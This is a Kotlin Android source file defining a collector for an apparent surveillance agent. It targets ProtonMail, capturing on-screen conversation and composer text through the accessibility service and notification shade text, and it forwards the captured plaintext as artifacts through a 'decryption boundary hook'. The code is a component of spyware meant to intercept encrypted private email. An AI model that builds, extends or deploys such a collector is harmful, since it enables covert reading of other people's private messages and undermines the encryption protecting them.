package com.myapp.agent.collectors

import android.content.Context
import android.util.Log

/**
 * Session collector for source="protonmail".
 *
 * Injection sources (real boundary, no third-party process rewrite):
 *  - [AccessibilityPlaintextCapture]: on-screen conversation/composer text
 *  - [NotificationPlaintextCapture]: notification shade text
 *
 * This class drains [com.myapp.agent.DecryptionBoundaryHook] into artifacts.
 */
class SessionCollectorProtonMail : Collector {
    override val source: String = "protonmail"

    override suspend fun drainAndForward(context: Context) {
        val a11y = AccessibilityPlaintextCapture.isEnabled(context)
        val notif = NotificationPlaintextCapture.isEnabled(context)
        if (!a11y && !notif) {
            Log.d(TAG, "$source: no injection surface enabled (a11y=$a11y notif=$notif)")
        }
        DecryptionBoundaryHookBridge.dispatchIfAny(source, context)
    }

    companion object {
        private const val TAG = "SessionCollectorProtonMail"
    }
}
